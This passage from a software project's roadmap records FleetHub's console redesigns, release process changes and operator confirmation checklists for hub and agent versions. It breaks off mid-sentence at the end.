# FleetHub — Feature Roadmap

Status: ✅ done · 🚧 partially done · 📋 planned (spec below)

> **Note on where things live (hub 1.114.0) — supersedes the 1.87.0 note below.** The tools
> went back to the machine page. **`/machine/<name>` is a device workspace**: Overview,
> Terminal, Backup, Firmware, Network and Files as tabs (`?tab=` slugs), a machine switcher
> beside the name that keeps the current tab, and a link to Remote. The Tools page kept only
> what was never about one PC and is now **Fleet tasks** (`/tools`): the fleet halves of Backup
> and Firmware. Old `/tools?tab=X&machine=Y` links redirect to that machine's tab; `/backups`
> and `/firmware` still land on Fleet tasks.
>
> *Why reverse 1.87.0.* Its reason — doing one tool to twenty PCs was a navigation each — was
> real, but one PC ended up in four places (health on its page, terminal in Tools, remote on
> Remote, delete in Inventory), the Tools column searched by name only and showed no health,
> and nothing in Tools linked back to the PC. Operators start from a PC far more often than
> from a tool. The switcher keeps the twenty-PCs case at two clicks per PC.
>
> *Rejected:* tools in a drawer over Inventory (a terminal needs the full width); keeping both
> Tools and the tabs (two consoles for one PC is how two viewers end up open on it); Remote as
> a tab (the Remote page keeps several sessions alive side by side, and an embedded second
> viewer would be a second session); folding Fleet tasks into Patches/Packages (backups and
> BIOS images are neither).
>
> **Hub 1.114.0, same redesign.** The sidebar is three sections — **Fleet** (Dashboard,
> Inventory, Map, Alerts), **Operate** (Remote, Packages, Patches, Fleet tasks, Rules, Device
> policy), **Administration** (Audit log, Sharing, Settings, Provisioning, Permission groups,
> Invites, Users, Download client) — each rendered only when it has a link for you. **Ctrl+K**
> (or the search field in the topbar) finds a device by name, serial, asset tag or OS, or a
> page by name; ←/→ picks Overview, Terminal, Files or Network before Enter. Neutrals, borders,
> shadows and the active-link style were refreshed in `tokens.css`; the palette is the first
> component built with Tailwind utilities.
> *Rejected:* a collapsible Administration group (a folded `<details>` takes its icons off the
> collapsed rail); server-side search (the roster is already filtered client-side, roadmap #6);
> page shortcuts kept in a second list (they are read off the capability-gated sidebar).
>
> **Hub 1.114.0, same redesign.** Asset Inventory is **Devices**. Each row has a menu (Open,
> Terminal, Files, Network, Wake now for an offline PC, Delete — which left its always-visible
> red button) and a checkbox; ticking rows brings up a bar to **wake the selection**, **deploy a
> package** to it (the Packages page opens with the dialog pre-filled; you still pick the package
> and confirm), or **export** it. **Export CSV** in the toolbar writes the rows on screen, with
> formula-looking cells neutralised because every field comes from the unauthenticated
> `/api/report`. Short results arrive as toasts; errors stay until dismissed.
> *Rejected:* renaming the url to `/devices` (bookmarks, tickets and `url_for` all name
> `/inventory`, and two names for one page is how the sidebar highlight drifts); a package
> picker on Devices (a second deploy dialog); a new bulk-wake endpoint (`/api/wake/fleet`
> already takes a `machines` list and applies scope); passing the selection in the url (host
> lists do not belong in bookmarks or history — it goes through `sessionStorage`).
>
> **Hub 1.114.0, same redesign — device groups.** A **device group** is a saved, named
> target filter: the include/exclude spec a rule already uses (named PCs, AD OU, custom field
> value, every PC), stored once under a name (`device_groups.py`, page at `/device-groups` in
> Operate). A rule can aim at a group (`group` selector, expanded at resolve time), the
> Packages deploy dialog can **Add a group** (a snapshot of its current in-scope members), and
> Devices can be filtered to a group. Writing needs the new **`manage_device_groups`**
> capability, and the writer's scope must cover every PC the group resolves to on create, edit
> *and* delete; reading and using a group is `view`, with definitions and member lists
> redacted to the caller's scope. A group a rule aims at cannot be deleted (409, naming the
> rules).
> *Rejected:* hand-picked member lists (they go stale the week a laptop is replaced — a
> `machines` selector still covers that case); groups inside groups (cycle detection and a
> recursive resolver on every rule tick, for what two include selectors already express);
> reusing `manage_rules` (editing a group changes what other people's rules reach); resolving
> a deployment's group live (a deployment must not change targets after it was confirmed).
>
> **Hub 1.160.0 — target and condition by operating system.** Groups and rules could see an
> OS only through `ad.os`, so "every Windows PC" missed every machine outside AD. A new `os`
> selector (any Windows / Linux / Android, or one of the Dashboard's buckets) and `os.*`
> condition variables (`os.family`, `os.release`, `os.name`, `os.version`, `os.build`,
> `os.arch`, `os.source`) read the agent's own report first and AD second, through the same
> `normalize_os` the Dashboard counts with — moved to `os_buckets.py` so `rules.py` can stay
> app-free. *Rejected:* `capabilities.platform_of` (every Windows agent in the field reports
> no platform, so it would match almost nothing); a free-text "OS contains" selector (it
> misfiles the early Windows 11 builds WMI still calls Windows 10); `os=unknown` as a target.
>
> **Hub 1.140.0 — console review.** A review against seeded edge-case data fixed numbers the
> console was getting wrong and the navigation around them:
> - **Values.** A missing reading is no longer drawn as 0 (fan "Driven at 0%", flat-0 live
>   charts, "0m" uptime); Windows 7/8 is **Windows 8.1 and older**, not Windows 10; the
>   Dashboard's *Live readings* and *Hottest* count online machines only; 0 °C and below
>   is shown as no reading (history and rules still see the raw value); alert kinds are
>   words, not enum names; "Agents behind" is a dash when there is no release to compare to.
> - **Contrast.** Light-theme status colours, the dark-theme danger colour, a solid focus
>   ring and heavier card borders, all to WCAG AA; buttons with white text use the new
>   `--accent-fill` / `--danger-fill`, because one blue cannot be both link-on-dark and
>   button-behind-white. A skip link reaches the framed page's `<main>`.
> - **Navigation.** A machine page lights **Devices** (it lit Dashboard) and has a breadcrumb.
>   **Administration folds** — this revisits the 1.114.0 rejection above rather than
>   ignoring it: the fold is not a `<details>`, and on the collapsed rail it does not exist,
>   so the objection (icons lost from the rail) no longer applies. It never hides the active
>   page. The topbar's version badges, language and email moved into an **account menu**.
> - **Pages.** Devices has status quick filters with counts, relative *Last seen*, Wake shown
>   only when something is offline, and stacked cards on a phone. Settings has a search box
>   and marks values changed from their default. The machine page's channel and sensor pins
>   moved into a closed **Machine settings** section. Long page intros clamp to two lines.
> *Rejected:* rejecting impossible temperatures at ingest (the report also carries the
> heartbeat and every other metric, and `readings.temp` is NOT NULL); raising `--text-sm`
> from 13px to 14px globally (it is the console's whole secondary scale, and 14px is
> `--text-base` — the step between body and metadata would vanish); renaming `/inventory`
> (still the 1.114.0 reasoning).

> **Note on where things live (hub 1.87.0).** The console was reorganised around what you
> are doing rather than which PC you are doing it to. **Terminal, Backup, Firmware and
> Network left the machine page** for a **Tools** page, one tool per tab with the machine
> picked from a column beside them; the standalone **Firmware** and **Backups** pages folded
> into the matching tabs as their fleet halves, and both old urls redirect. The machine page
> keeps **Overview only** (every section of which now folds and remembers it) plus deep links
> into Tools. The **Dashboard is fleet-wide** — counts, OS mix, live aggregates, activity and
> a few ranked attention lists, from one `/api/fleet/summary` — and machines are reached
> through Asset Inventory. Entries below describe the features themselves and still hold;
> where one says "the Firmware tab on the machine page" or "the Backups page", read it as
> the corresponding Tools tab.

> **Note on `companion.py`.** The Python companion agent has been removed from the repo;
> the C#/.NET agent in `agent/` is the only telemetry client. Entries below that credit a
> companion release (e.g. "agent 3.18.0 / companion 2.12.0") are kept as accurate release
> history — they record what shipped at the time. Nothing new goes into that column.

---

## 🧪 Waiting for confirmation   ·   updated 2026-11-24

**How releases work since 2026-11-24.** Every change is a PR into `main`. Each one adds below
what an operator has to confirm, on the **test hub** (a hub pinned to the newest `X.Y.Z` image)
or on the **beta PCs** (agents on the beta channel, which read `agent.manifest.beta.json` from
`main`). A release moves on when its own boxes are ticked: production hosts move their
`HUB_TAG` pin to that hub version, and an agent beta is promoted by copying its beta manifest
over the stable one. A box that fails stays open with what went wrong written next to it, and
the fix is a PR into `main` like anything else. The boxes below from before 2026-11-24 are owed
on the production hub (or the named agent), as each send note says.

### History badges compare against the fleet   ·   hub 1.195.0

Each history card's badge now compares the PC's latest reading with the fleet's average over
the same range. On the test hub, with at least two PCs reporting:
- [ ] A PC that runs hotter than the rest: its Temperature badge reads *+N °C vs fleet avg* in
  amber, and hovering it shows the fleet's average and the number of PCs.
- [ ] A typical PC reads *in line with fleet* on most cards.
- [ ] The 7 d and 30 d ranges show their badges within a second or two of the charts.
- [ ] A metric only one PC reports (a single laptop's Battery) keeps the old *vs avg* badge.

### Overview cards keep their own height   ·   hub 1.194.5

The Overview is two column stacks now (live tiles, Storage, Posture on the left; profile,
Cooling, Drive encryption on the right) instead of grid rows that stretched a card to its
neighbour. On the test hub:
- [ ] A PC with Drive encryption shown: Storage sits right under GPU and Memory, no empty band
  between them, and Storage is only as tall as its disks.
- [ ] A PC with no fans, no posture and no encryption: nothing leaves a gap on either side.
- [ ] A narrow window (or the phone): one column in the order live tiles, profile, Storage,
  Cooling, Posture, encryption.

### Hub starts at once after the readings change   ·   hub 1.194.4

Replaces 1.194.3's table copy with an in-place schema change. Test hub that was on 1.194.2 or
earlier, with a few weeks of readings:
- [ ] Update to 1.194.4: the console is back within seconds of the service starting, and the
  hub log shows `readings.temp may now be empty` once.
- [ ] Restart the service: the line does not appear again, and the console comes back as fast.
- [ ] The 1.194.3 boxes below, on this version.

### History for a PC without a CPU temperature   ·   hub 1.194.3

Test hub, with a PC whose Temperature card shows no reading:
- [ ] Other machine pages still show their earlier history after the update (check on 1.194.4:
  1.194.3's start-up copy kept hubs with large databases down, see above).
- [ ] An hour after the update, that PC's 1 h pill shows the hour of CPU load and memory
  without the page having been open.
- [ ] Its Temperature card and temperature chart still show no reading, not 0 °C.

### History ranges on a hub in another time zone   ·   hub 1.194.2

Test hub in Docker (UTC), browser in a time zone that is not UTC, on a PC that has reported
for the last day:
- [ ] Machine page, 1 h pill: the cards fill the whole hour, and hovering the newest point
  shows the current time, not a time three hours off.
- [ ] 6 h and 24 h pills: the cards fill the whole range, and the line joins the live points at
  the right edge without a jump.
- [ ] After 9 PM local time (or whenever UTC has passed midnight), the 1 h pill still fills.
- [ ] A past day from the day picker shows that whole local day.

### Uptime after a restart   ·   hub 1.194.1 + Windows agent (next release, unreleased)

Issue #237. Test hub, with a rule on `sys.uptime_days > 7` (or the existing restart rule):
- [ ] On a PC up for more than 7 days, restart it. Within ten minutes of it reporting again,
  the rule's preview for that PC shows an uptime under a day, matching Task Manager and the
  machine page, and the rule does not fire on it.
- [ ] Restart the hub, then preview the same rule again: it still shows the short uptime (the saved
  value), not the one from before the PC's restart.
- [ ] Machine report with the uptime column: the PC shows an uptime, not an empty cell.

Beta PCs, after the next Windows agent release:
- [ ] Restart a PC with its network cable out, plug it in after a minute: the machine page
  shows the new uptime with the first report, not ten minutes later.

### The agent follows the PC's language   ·   Windows agent (next MINOR, unreleased)

Beta PCs, with the ticket tray switched on:
- [ ] On a PC whose Windows display language is German, the tray menu, *Report a problem* and
  *My tickets* windows are in German, and a ticket still arrives on the hub with its urgency.
- [ ] Start a remote session to that PC: the consent prompt, its countdown and the *Recording
  Screen* badge are in German. A message with a timeout counts down in German.
- [ ] *Language* → *Español* in the tray menu: the menu changes at once, the next ticket window
  and the next consent prompt are in Spanish, and both survive signing out and back in.
- [ ] *Language* → *Same as Windows* brings German back.
- [ ] On a PC set to a language the hub does not speak (French, say), everything is in English.

### Deploy settings on the Packages page   ·   hub 1.194.0

Test hub, signed in as an operator who can deploy packages but has no settings permission:
- [ ] Packages → Settings lists the four deploy settings with their labels, ranges and defaults.
- [ ] Set *Largest package file* to 1024, leave the box: it says Saved, and an installer over
  512 MB now uploads (with any reverse proxy's own limit raised).
- [ ] Type 5000: it is refused with a message under the field, and the stored value stays.
- [ ] Reset brings it back to 512, and the audit log shows both changes.
- [ ] An operator without deploy permission cannot open the Packages page at all.

### Alerts tab flicker on dismiss   ·   hub 1.193.1

Test hub, on the Alerts tab with at least three open alerts, one pair of them bundled:
- [ ] Dismiss a single alert. Only that card goes: no empty list, and no flicker in the ten
  seconds after.
- [ ] Dismiss one alert out of a bundle. The bundle updates, and the cards outside it do not move.

### Packages page opens on Packages   ·   hub 1.193.1

Test hub:
- [ ] Deploy a package (it switches to Deployments), go to another page, then open Packages from
  the sidebar. It opens on the Packages tab.
- [ ] *Deployments in flight* on the Dashboard still opens the Deployments tab.

### Beta branch retired (2026-11-24)

**Decision.** The `beta` branch is retired. Hubs are staged by pinning an exact image tag,
agents by the beta channel manifest, and both already live on `main`.

**Why.** The branch was meant as a gate and did not work as one:
- `beta` reached `main` unconfirmed on the owner's call three times in a row (2026-11-03,
  2026-11-15, 2026-11-24), and the list below had grown to 77 open boxes by the last of them.
- **It held back the very beta PCs it was for.** Agents read both manifests from `main`
  (`AgentConfig.cs`, `channels.agent_manifest_url`), so an agent beta committed to `beta`
  reached no PC until the batch merge: agent 3.53.0 was cut as a beta and reached beta PCs
  only on 2026-11-24.
- It cost a second numbering line (bump against `beta`, not `main`), workflow changes that had
  to land on both branches (#164), the `HUB_TAG=latest` trap (*Move the Docker hosts first*),
  and a release PR of 56 commits that nobody could review as a whole.

**Rejected alternatives.**
- *Keep the branch and enforce the gate.* That would have kept the delay on agent betas, which
  no amount of discipline fixes, and the gate had been overridden at every release since
  2026-11-03.
- *Tags alone, with no agent beta channel either.* An exact-version pin (#21) is a rollback,
  not a stage: the agent's own updater installs it, so a release that breaks the updater, the
  heartbeat or the service start leaves the pin unable to reach the PCs it broke. The beta
  manifest costs one extra signed file and keeps a few PCs between a release and the fleet.
- *Keep a hub beta channel built from `main`.* A hub needs no moving beta pointer when every
  build already has an immutable `X.Y.Z` tag to pin.

**One gap stays open:** a hub installed with the Windows installer cannot be pinned to a tag.
With auto-update on, it takes every push to `main`. A production installer hub keeps
auto-update off and is updated by hand once the test hub has checked out.

**Retiring it, in this order** -- nothing warns after step 6, so steps 1 to 4 come first:
- [x] **1. Workflows off `beta`** (a workflow-only PR into `main`). `claude-fix.yml` cuts its
  branches from `origin/beta` and fails once the branch is gone; cut them from `main`.
  `claude-review.yml` and `codeql.yml` drop their `beta` trigger. **Done 2026-11-24 in #224.**
  `hub-image.yml` keeps its `beta` path: it goes inert with the branch,
  and the `latest` step still reads the frozen `beta-latest`, so removing it is cleanup.
- [x] **2. Open PRs into `beta`** are merged into it or retargeted to `main`. **Done
  2026-11-24:** #214 (Authenticode signing) retargeted to `main`, and no PR into `beta` is
  left. `git log origin/main..origin/beta` then held only #221's roadmap note, whose content is
  the 2026-11-24 send paragraph below, so nothing is lost with the branch.
- [ ] **3. Installer hubs.** Every hub whose *This hub's release channel* reads *Beta* is set to
  *Stable*. A beta hub left behind reads `HUB_VERSION` from a branch that no longer exists and
  silently stops updating. **Step 7 does not do this for you:** a beta hub reads `beta`, which
  stays at 1.185.0, so it never sees the 1.186.0 that removes the setting.
- [ ] **4. Docker hosts.** Every host on `HUB_TAG=beta-latest`, `beta` or `latest` is set to an
  exact `X.Y.Z` (or `stable-latest`). `beta-latest` never moves again.
- [x] **5. Docs.** CLAUDE.md, VERSIONING.md, docs/installation.md and the Docker template
  describe the one-branch flow. **Done 2026-11-24 in #223**, the PR that wrote this entry,
  merged after #224.
- [ ] **6. Delete the `beta` branch** on GitHub.
- [x] **7. Hub cleanup** (a hub change, so a `HUB_VERSION` bump and release notes): no
  operator can pick a channel that reads a missing branch. **Done 2026-11-24 in #226, hub 1.186.0.**
  It removes the `hub.update_channel` setting outright rather than leaving it with one
  choice, and replaces `channels._REFS` with a single `HUB_REF = "main"`. A hub's stored row
  for the key is skipped like any key that left the registry, so no migration is needed. The
  agent and client *Beta* choices stay: those manifests live on `main` (the client's is
  served from `hub/`).

**Hub 1.192.0: agent downloads through the hub, for PCs that cannot reach GitHub** (#33,
phase 1). Confirm on the test hub, then on a PC behind the blocking firewall (FSUP1109 was the
one that failed on 2026-11-26):
- [ ] **The copy fills.** A minute or two after the hub starts, **Administration → Onboarding**
  shows the Windows and Linux stable (and beta) versions, the installers, PawnIO, no errors, and
  about 450 MB. `logs/release_mirror/index.json` exists.
- [ ] **Blocked PC onboards.** The same `Invoke-Command` one-liner that failed on FSUP1109 now
  installs: the installer comes from `<hub>/api/agent/dist/repo/...`, the manifest and binary
  from the hub after GitHub fails, PawnIO from the hub, and the PC enrols.
- [ ] **Unblocked PC unchanged.** A PC with internet access onboards with every file from GitHub
  (its output names the GitHub URLs).
- [ ] **Agent port.** On a hub with `FLEETHUB_AGENT_PORT`, `/api/agent/dist/repo/agent/agent.manifest.json`
  answers on the agent port, and `/api/release-mirror/status` does not.
- [ ] **Switch off.** Turning **Settings → Fleet → Agent downloads through this hub** off makes
  the dist routes 404 at once, the card says *Off*, and the next round deletes the copy.

**Hub 1.193.0: onboarding runs the installer in its own process** (#33, Kaspersky). On 1.192.0
the *Blocked PC onboards* box above failed on FIND1136: Kaspersky killed `onboard.ps1` when it
started a second PowerShell for the installer (KES event 4662). Confirm on that PC:
- [ ] **Kaspersky PC onboards.** The same one-liner through `Invoke-Command` now prints the
  installer's banner and steps and ends with *Done*, and Kaspersky logs no 4662 against
  `onboard.ps1`. Delete the `C:\ProgramData\FleetHub-Onboard-*` folders the failed runs left.
- [ ] **A failing install says so.** Run it with the hub's copy switched off on a PC that cannot
  reach GitHub: the output ends with *FleetHub onboarding failed: The agent installer failed
  (exit code 1)*, and the code is still unused on the Onboarding page.

**Windows agent 3.54.0 and Linux agent 0.6.0: updates through the hub** (#33, phases 2 and 3).
Cut on beta after hub 1.192.0 is confirmed. Confirm on beta PCs:
- [ ] **Blocked PC updates.** On a beta PC that cannot reach GitHub (FSUP1109's network), run the
  catch-up script once; the agent comes back on 3.54.0 with its enrollment. Then publish the next
  beta: the PC updates by itself, and its log says *reading the manifest through the hub* and
  *downloaded ... through the hub*.
- [ ] **Unblocked PC unchanged.** A beta PC with internet access updates from GitHub, and its log
  has no *through the hub* line.
- [ ] **Linux.** The same two on a Linux beta box (0.6.0), with the Linux catch-up script.

**Windows agent 3.55.0: the agent installs PawnIO itself** (#33). Not cut yet: release it with
`agent/release.ps1 -Version 3.55.0 -Channel beta -NotesFile .\release-notes\3.55.0.md`. Confirm
on beta PCs:
- [ ] **A PC without the driver heals.** On a beta PC with no PawnIO service, the agent log says
  *driver missing; running PawnIO setup*, then *driver installed; reopening the sensors*, and
  the PC's temperatures appear in the console without a service restart.
- [ ] **Behind a behaviour engine.** On a PC whose endpoint security killed the onboarding
  script at *Installing PawnIO driver*, the agent's own install is not blocked, and the
  security product logs nothing against `FleetHubAgent.exe`.
- [ ] **No internet.** On a PC that cannot reach GitHub, the log says *downloaded through the
  hub* and the driver installs.
- [ ] **Onboarding, once 3.55.0 is stable.** `agent-install.ps1` prints *Left to the agent:
  3.55.0 installs PawnIO itself* at *Installing PawnIO driver*, starts no PawnIO setup of its
  own, and the PC has the driver a minute after its agent starts. Until then the installer
  keeps running PawnIO itself, because a first install always takes the stable agent.

**Hub 1.191.0: the S3 destination test checks the PCs' pre-signed upload links** (#1b).
Confirm on the test hub, against the MinIO AIStor destination:
- [ ] **Wrong case caught.** With the access key entered in mixed case, *Test connection* fails
  with the message naming the key's case, instead of passing. The probe object is gone from
  `<prefix>/hub-db/` afterwards.
- [ ] **Right case passes.** With the key re-entered in lowercase, the test passes and a PC's
  *Back up now* uploads instead of failing with *Error while copying content to a stream*.
- [ ] **WebDAV unchanged.** A WebDAV destination still tests green.

**Hub 1.190.0: remote view attended / unattended / off per OU or folder** (#2 through #32).
Confirm on the test hub:
- [ ] **Attended by policy.** A policy with *Consent mode = Attended* linked to an OU (or folder)
  holding a test PC: starting remote on it shows the consent prompt on the PC and *waiting for
  the person at the PC to approve* in the viewer; a PC outside that OU still connects unattended.
- [ ] **Off by policy.** *Allow remote view/control = off* in a policy on that OU: Start is refused
  with the Group Policy message; the PC's Resultant Set of Policy names the policy.
- [ ] **Kill switch.** Fleet-wide *Allow remote view/control* off, a policy setting it on: still
  refused.
- [ ] **No config churn.** Linking either remote setting does not push a new agent config to the
  PCs under the OU (their config version is unchanged).

**Hub 1.188.0: the console off the internet, agents still on it** (*Console and agent channel
on separate listeners* below). Confirm on the test hub, behind nginx:
- [ ] **Unsplit hub unchanged.** The test hub updates to 1.188.0 with neither new key set: one
  `[serve]` listener line, sign-in, live updates and agents exactly as on 1.187.0.
- [ ] **Console address.** With `CONSOLE_URL` set and its redirect URI registered, Google or
  OIDC sign-in through the internal name returns to the internal name, and a console tab's
  live updates work (Socket.IO origin).
- [ ] **Agent listener.** With `FLEETHUB_AGENT_PORT=29444`, `/login` on 29444 is `404`, and
  `/api/agent/commands` is `401`. A typo in the port stops the hub with *Refusing to start*.
- [ ] **Agents through the public block.** After repointing nginx, an internet PC (phone
  hotspot) keeps its heartbeat, runs a queued script within the long-poll, pulls a file over
  100 MB, opens a terminal and a Remote View session, and finishes a backup.
- [ ] **Onboarding from outside.** A new PC on a phone hotspot opens the `/onboarding` link
  with its styling and enrols with a code.
- [ ] **From outside, nothing of the console.** `/`, `/login`, `/socket.io/` and
  `/static/js/app.js` on the public name are `404`, and the internal name does not resolve.
- [ ] **Invite link** copied after the split carries `CONSOLE_URL` and opens on the LAN.

**Hub 1.189.0: bento Dashboard and machine Overview.** Chosen from a layout review
(2026-11-24): variant B for the Overview (ring gauges, one tall *Device profile* tile) and D2
for the Dashboard (a fleet-health ring as the hero). Rejected: a CPU sparkline in the Overview,
because it repeated the history charts lower on the same page, and a one-line metadata strip,
because it truncated the model and OU at laptop width. On the Dashboard, a row of gauges was
rejected because "open alerts" has no 100%, and a three-column layout because it squeezed the
OS names. Confirm on the test hub:
- [ ] **No row jumping.** A desktop that reports CPU clock and power and a laptop that does not
  show the profile tile in the same place, and only the missing *line* is gone from the CPU tile.
- [ ] **Gauges move live.** CPU load and temperature rings follow the readings without a
  refresh; a CPU at or over the hot threshold turns its tile red as before.
- [ ] **OU and copy.** A long OU reads as `domain / OU / OU` with the DN on hover; the copy
  buttons put the serial, the tags and the full DN on the clipboard (and select the text on an
  `http://` hub, where the clipboard API is refused).
- [ ] **Lower Overview tiles (G1).** Storage, Cooling, Posture and Drive encryption are tiles
  with no fold; on a PC without posture, BitLocker or fans the grid closes up rather than
  leaving holes. The posture checklist lists failed checks first and the CIS safeguard shows
  on hover; Reveal on a BitLocker row still shows and audits the key. Rejected for this part:
  rings for every panel (F), which made a disk, a checklist and a fan look alike, and themed
  headings (E2), which were the old sections again. An always-visible "top processes" tile
  was dropped from G1 as drawn: it would keep the agent sampling for every open page.
- [ ] **Drawers.** History opens by default as before; Processes and Sensors still start
  sampling only when opened and stop when closed; Lock and wipe is last and starts closed.
- [ ] **History cards (M1).** Every metric the PC reports has a card; the badge, minimum and
  peak follow a zoom; the peak dot matches the peak caption; Expand shows the axes; Live, 1 h,
  6 h and 24 h follow new readings without dropping points older than two hours; a past day
  lights 24 h. Rejected: sparkline rows (H1, too flat at 26 px), one chart with tabs (M2, one
  metric at a time) and stacked strips (M3, a charting rewrite).
- [ ] **7 d and 30 d.** On a PC with a month of readings, 30 d draws the whole month at 1h
  (about 720 points per card) and 7 d at 15m; neither request carries `date`; the peak
  caption names the day; zoom and pan stay inside the 30 days. A day that only exists in a
  CSV archive appears in the range rather than as a gap. Server side: `15m` and `1h` buckets,
  auto picks 1h past eight days (unchanged below), and a multi-day window imports at most 31
  days of archive per request (`MAX_HISTORY_IMPORT_DAYS`). Live readings are not appended
  to a 7 d or 30 d chart -- a raw point per second on an hourly series drew a fringe -- so
  those cards refresh on the next range change or Reset. Time the FIRST 30 d request after a
  hub restart on a hub with archives: it imports up to 31 CSV days inside the request (each
  is then marked imported), so it may be slow once. If it is too slow, the import belongs in
  the background, not in the request.
- [ ] **Dashboard numbers agree** with the 1.188.0 Dashboard: online + offline is the ring's
  total, and every count the old folds showed appears once in a tile.
- [ ] **Both themes and narrow widths.** Light and dark, the sidebar collapsed and expanded, and
  a phone width: no tile overflows and the hero's list drops under its ring.

`main` and `beta` were both at hub **1.185.0** on 2026-11-24 (agent 3.53.0 beta, stable 3.50.0). The `beta` → `main` PR of 2026-10-22 carried
hub 1.159.0 through 1.165.0. Everything for 1.159.0 through 1.164.0 was confirmed on the beta
hub that day, except the two items still open below.

**2026-11-03: hub 1.167.0 through 1.178.1 sent to `main` unconfirmed, on the owner's call.** Every
box still open below was open when that `beta` → `main` PR was opened, so each is now owed on the
production hub (or the named agent) instead of the beta one -- the same footing as 1.165.0. They
stay here until ticked. **Before merging it, do *Move the Docker hosts first*:** a Docker host
still on `HUB_TAG=latest` follows whichever channel is newer once that workflow is live. The
same PR syncs `.github/workflows/hub-image.yml` on `beta` to `main`'s bytes, because `main` had
taken workflow-only fixes (#196 and after) that `beta` never got, and the release would
otherwise have stopped on a conflict in that file.

**2026-11-15: hub 1.179.0 and agent 3.51.0's beta manifest sent to `main` unconfirmed, on the
owner's call.** Every box still open below -- all of 1.179.0's among them -- is now owed on the
production hub (or the named agent), the same footing as the 2026-11-03 release. The stable
agent manifest is unchanged at 3.50.0, so no stable PC updates. The only conflict was the agent
version pair, 3.50.0 on `main` against 3.51.0 on `beta`, kept at 3.51.0 because a version never
goes backwards. *Move the Docker hosts first* is still open but did not block this one: with
`main` and `beta` on the same hub version, a host on `HUB_TAG=latest` gets 1.179.0 whichever
channel it follows. It blocks the next release in which `beta` runs ahead of `main` again.

**2026-11-24: `beta` (hub 1.185.0, agent 3.53.0 beta, Linux agent 0.4.1 beta) sent to `main`
unconfirmed, on the owner's call** (PR #222). The 77 open boxes below were open at the time and
stay here until ticked, on the same footing as the 2026-11-03 and 2026-11-15 releases. This one
went ahead of *Move the Docker hosts first*, which was still open while `beta` ran ahead of
`main`. The stable agent manifests did not move (Windows 3.50.0, Linux 0.3.0); only the beta
manifests did. It was the last `beta` → `main` PR -- see *Beta branch retired* above.

**Hub 1.159.0 — Group Policy, waiting on agent 3.48.0** (#163)
- [x] **Group Policy** -- agent 3.48.0 beta first, then the on-PC checks in *Owed locally*
  item 4c below (apply, Managed elsewhere, unlink removes).
  The hub half is on `main` and does nothing on its own: a PC is only sent a policy document
  once its agent reports `gpo_version`, and no released agent does yet.
  **Update 2026-10-22:** 3.48.0 was cut on `main` as a stable release (tag `agent-v3.48.0`,
  not `-Channel beta`), so it skipped the beta pass and reaches every stable PC. Nothing
  changes on a PC until a policy with registry values is linked above it, so the on-PC checks
  in item 4c are now owed on one test OU of production PCs before linking anything wider.

**Hub 1.175.0 — battery charge for rules and history** (`metric.battery_pct`)
- [x] **A Latitude charts its battery.** On the beta hub, open OPENCLAW's or DOCKERSTATION's
  machine page (both Dell Latitude 3520) and check that a **Battery** chart appears with the
  charge Windows shows. Then create a rule `metric.battery_pct < 70` for the two and check that
  `/api/rules/variables/<machine>` resolves it to a number, not *unknown*.
  The hub reads LibreHardwareMonitor's `Charge Level` from the sensor block the agent already
  sends, so no agent release is part of this. **If the chart stays absent**, look for a
  `/battery/...` block in **All sensors**. If there is none, LHM does not see the battery on
  that model. The follow-up would then be an agent-side `Win32_Battery` reader reusing
  `FirmwareFlasher.ReadPower()`, cut as an agent beta. It was rejected for now because the
  hub-only change may already be enough.
- [x] **A desktop shows no Battery chart**, and the same rule reads *unknown* there and does
  not fire.

**Agent 3.48.1 — terminal teardown ends the shell itself** (#175, SonarCloud S3869)
- [x] **Closing a terminal ends its shell.** On a beta PC, open a terminal from the console,
  run `ping -t localhost`, close the tab, and check in Task Manager that neither the shell
  nor `ping` survives. `ConPtyProcess.Dispose` asked `HasExited` after setting `_disposed`, so
  `TerminateProcess` never ran and the root shell was left to `ClosePseudoConsole`.

**Android agent (next beta) — the provisioning QR actually enrolls the device**
- [x] **QR enrolls hands-off.** Factory-reset a phone, scan a QR minted by the hub, and let
  the wizard finish. The app opens on its status, not on the setup screen, and the device
  appears in the console enrolled, with no URL or secret typed. `adb logcat -s FleetHubAgent`
  shows *Adopted hub URL from the QR* and *Adopted the enrollment secret from the QR*, and
  never *No provisioning extras*. The bundle is a `PersistableBundle`, which
  `Intent.getBundleExtra` silently returns as null, so every QR-provisioned device until now
  had been throwing the hub URL and secret away.

**Android agent (next beta) — wipe actually erases, and a managed device's hub URL is locked**
- [x] **Wipe erases on Android 14+.** On a scratch fully managed phone on Android 14 or later,
  wipe it from the console. It reboots into the factory reset within about ten seconds of the
  command reading *done*, and stops reporting. Until now `wipeData` threw
  `IllegalStateException` on every Android 14+ device (target SDK 36, system user), after the
  console had already been told the wipe had started; the agent now calls `wipeDevice` there.
  Seen on SM-A155M-42608627 (Android 16), which kept reporting after a "successful" wipe.
- [x] **Hub URL is locked on a device owner.** On a QR-provisioned phone, open the app →
  *Advanced*: the hub field is greyed out, labelled as set by provisioning, and shows the real
  hub. *Save* with only a secret typed still works.
- [x] **Still editable where it should be.** On a phone with the agent sideloaded (no device
  owner), the hub field can be changed and saved as before.
- Still open, not in this release: a wipe the platform refuses is reported to nobody. The
  command has to answer before the wipe fires, so a refusal can only reach the hub as a
  later heartbeat field, which needs hub work.

**Hub image channel tags: `stable-latest`, `beta-latest`, `latest`** (#28; workflow on `main` and `beta`)
A compose host now picks its line by `HUB_TAG` alone: `stable-latest` follows `main`,
`beta-latest` follows `beta`, and `latest` moves to whichever channel published the higher
`HUB_VERSION` (on a tie, the `main` build). `beta` no longer moves. `compose.yaml` and
`example.env` default to `stable-latest`. Rejected: keeping `latest` as a second name for
`main` -- two tags for one line, and none for "the newest hub there is", which is what the
operators asked for. Nothing is published until the next push touching `hub/` on each branch.
- [ ] **Move the Docker hosts first.** Before the workflow reaches `main`, set every Docker
  hub host's `.env` from `HUB_TAG=latest` to `stable-latest` (and `beta` to `beta-latest`). A
  host left on `latest` pulls the next beta build; one left on `beta` stays where it is.
- [ ] **Beta publish.** The next beta hub release pushes `beta-X.Y.Z`, `beta-latest` and, since
  beta is ahead of `main`, `latest`, all sharing one digest. The *Push* log says so.
- [ ] **Stable publish.** The `beta` → `main` release pushes `X.Y.Z` and `stable-latest`, and
  moves `latest` to the stable build (same number as beta: a tie goes to `main`).
- [ ] **No step back.** A later beta re-run, or a `main` release with a lower number than
  `latest`, logs *is not newer, so it stays there* and leaves `latest` alone.

**Hub image renamed to `ghcr.io/aw08-2004/fleethub`** (#28; workflow on `main` and `beta`)
The workflow now publishes `fleethub` first and mirrors every tag to `temp_monitor-hub`, the
